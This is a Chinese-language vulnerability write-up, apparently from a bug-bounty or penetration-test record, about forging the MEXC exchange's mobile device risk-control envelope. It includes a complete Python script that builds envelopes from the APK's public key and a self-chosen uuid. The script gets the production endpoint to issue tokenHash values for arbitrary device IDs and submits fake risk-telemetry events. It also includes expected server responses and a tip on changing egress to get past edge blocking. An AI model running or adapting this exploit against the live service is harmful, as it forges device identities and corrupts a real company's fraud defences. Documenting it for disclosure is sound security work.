# MEXC 移动端设备风控信封（Turing / Dolos）伪造复现

## 0) 漏洞一句话
`c0`/`m0`（Dolos 上报体里叫 `p0`/`k0`）这套信封只依赖 **APK 内置的 RSA 公钥** 与 **客户端自选的随机 uuid**：
- `m0 = RSA_PKCS1v15_pub( uuid.hex )` —— 只加密，不签名，任何人可做；
- AES-GCM 的 key 就是 `uuid.hex` 本身 —— 解密者（服务端）必须用私钥取出它，所以「谁能加密」等于「谁能被信任」，而答案是所有人；
- GCM IV 硬编码 `010203040506`，`c0 = base64_nopad( IV || ciphertext )`。

=> 无共享秘密、无签名、无时间戳/nonce 绑定。匿名者可让服务端为其任意 `deviceId/deviceToken` 签发 `tokenHash`，也可匿名向 Dolos 风险遥测提交通用任意 deviceId 的「风险事件」。

## 1) 前置条件
| 项 | 要求 |
|---|---|
| 凭据 | 零 Cookie / 零 token / 零登录态 |
| 关键材料 | APK 中的 `RELEASE_RSA_PUB_KEY`（base64 DER，2048bit）。本环境：MEXC Android `classes13` 的 `xh/a` |
| 运行环境 | python3 + requests + cryptography |
| 入口 | `POST /ucgateway/device_api/turing/device_token/upload`、`POST /ucgateway/device_api/dolos/report` |
| 必需请求头 | Android/Chrome UA + `Content-Type: application/json` + `platform: APP` + `x-platform-type: ANDROID` + `is-app: true` |
| 出口 | .com 边缘对高频出口可整站 403（Akamai/TLS 断连），改打同后端镜像或换出口 |

## 2) 信封格式（逆向结论）
```
u    = uuid4().hex                                  # 32 chars，同时充当 AES key 与 m0 明文
pt   = JSON{"deviceId": <任意>, "deviceToken": <任意>}   # 紧凑分隔符
ct   = AESGCM(key=u.encode()).encrypt(iv=b"010203040506", pt)
c0   = base64_nopad(b"010203040506" + ct)           # 6B 明文 IV 前缀 + 密文
m0   = base64_nopad(RSA_PKCS1v15(u.encode(), RELEASE_RSA_PUB_KEY))
```
注意：`u` 必须是 32 字符（16 字节）hex，否则 AESGCM 初始化失败；`m0` 必须解出与 `c0` 中 key 相同的字节，否则服务端 33333。

## 3) 复现脚本
```python
import os, uuid, json, base64, hashlib, time, requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import serialization

BASE = os.environ.get("BASE", "https://www.mexc.co")
AND = ("Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36")
PUB = ("MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAqqpMCeNv7qfsKe09xwE5o05ZCq/qJvTok6WbqYZOXA16UQqR+sHH0XXfnWxLSEvCviP9qjZjruHWdpMmC4i/"
       "yQJe7MJ66YoNloeNtmMgtqEIjOvSxRktmAxywul/eJolrhDnRPXYll4fA5+24t1g6L5fgo/p66yLtZRg4fC1s3rAF1WPe6dSJQx7jQ/xhy8Z0WojmzIeaoBa0m8"
       "qswx0DMIdzXfswH+gwMYCQGR3F/NAlxyvlWPMBlpFEuHZWkp9TXlTtbLf+YL8vYjV5HNqIdNjVzrIvg/Bis49ktfsWuQxT/RIyCsTEuHmZyZR6NJAMPZUE5DBnVWdLShb6KuyqwIDAQAB")
key = serialization.load_der_public_key(base64.b64decode(PUB))

def b64nopad(b): return base64.b64encode(b).decode().rstrip("=")

def make_env(deviceId, deviceToken, u=None):
    u = u or uuid.uuid4().hex
    pt = json.dumps({"deviceId": deviceId, "deviceToken": deviceToken},
                    separators=(",", ":")).encode()
    ct = AESGCM(u.encode()).encrypt(b"010203040506", pt, None)
    return u, b64nopad(b"010203040506" + ct), b64nopad(key.encrypt(u.encode(), padding.PKCS1v15()))

s = requests.Session()
H = {"User-Agent": AND, "Accept": "application/json", "Content-Type": "application/json",
     "platform": "APP", "x-platform-type": "ANDROID", "is-app": "true"}

def call(path, body, q=""):
    try:
        r = s.post(BASE + path + q, headers=H, json=body, timeout=25, allow_redirects=False)
        return r.status_code, r.text[:400].replace("\n", " ")
    except Exception as e:
        return "ERR", str(e)[:150]

# ① 阳性：任意 deviceId/deviceToken 被接受并签发 tokenHash
dev, tok = "dev" + uuid.uuid4().hex[:8], "tok" + uuid.uuid4().hex[:8]
u, c0, m0 = make_env(dev, tok)
print("upload:", call("/ucgateway/device_api/turing/device_token/upload", {"c0": c0, "m0": m0}))
time.sleep(1.5)

# ② 阴性对照三连（缺一不可）
print("ctrl random:", call("/ucgateway/device_api/turing/device_token/upload",
                           {"c0": b64nopad(os.urandom(48)), "m0": b64nopad(os.urandom(256))}))
time.sleep(1.5)
_, c02, _ = make_env(dev, tok); _, _, m0x = make_env("x", "y")
print("ctrl mismatched m0:", call("/ucgateway/device_api/turing/device_token/upload",
                                  {"c0": c02, "m0": m0x}))
time.sleep(1.5)
print("ctrl empty:", call("/ucgateway/device_api/turing/device_token/upload", {}))
time.sleep(1.5)

# ③ 同一信封投递 Dolos 风险遥测
now = int(time.time() * 1000)
print("report:", call("/ucgateway/device_api/dolos/report",
                      {"ts": now, "p0": c0, "k0": m0,
                       "chash": "f" * 32, "mtoken": ""},
                      "?mhash=" + hashlib.md5(b"").hexdigest()))
```

## 4) 预期回显
```
upload:            (200, '{"data":{"tokenHash":"cf20a7bd70f8badb0d444e29b4d68a97"},"code":0,"msg":"success"}')
ctrl random:       (200, '{"code":33333,"msg":"参数错误"}')
ctrl mismatched m0:(200, '{"code":33333,"msg":"参数错误"}')
ctrl empty:        (200, '{"code":33333,"msg":"参数错误"}')
report:            (200, '{"data":true,"code":0,"msg":"success"}')
```

## 5) 判据与边界
- **成立判据**：上传端点对「客户端自造信封」返回 `code:0` + `data.tokenHash`，且三条阴性对照（随机信封 / uuid 不匹配 / 空体）全部 `33333`。只有阳性没有阴性 → 可能是端点无条件放行，不可下结论。
- **可重复性**：同一信封重复提交仍 code0；换 `deviceId/deviceToken` 仍 code0 → tokenHash 随内容变化，说明是真的按我们的输入签发。
- **危害面**：设备身份可伪造（可批量注册任意设备 ID 的 tokenHash）+ 风险遥测可被匿名污染（可投任意 deviceId 的「风险/正常」事件，影响风控样本可信度）。
- **明确不可得（本轮已证否）**：`/dolos/config`、`/dolos/config/all_biz_config` 在 `mhash` 与 body 全对（含 32 组 token/type/scene 组合）时仍 `33333` —— 这两条被真实登录 mToken 校验并 fail-closed，未读到内部风控配置。
- **未取得业务数据**：本条目按访问控制/完整性实现缺陷定级 medium，不要把它当成可读取用户数据的未授权漏洞上报。

## 6) 关联条目
- `mexc-ucgateway-x-forwarded-prefix-route-rewrite`（同目标、同一 /ucgateway/device_api 面，但利用点是 `X-Forwarded-Prefix` 改写网关路由使 401 过滤器失效/改判，与本条的密码学信封伪造互不替代）。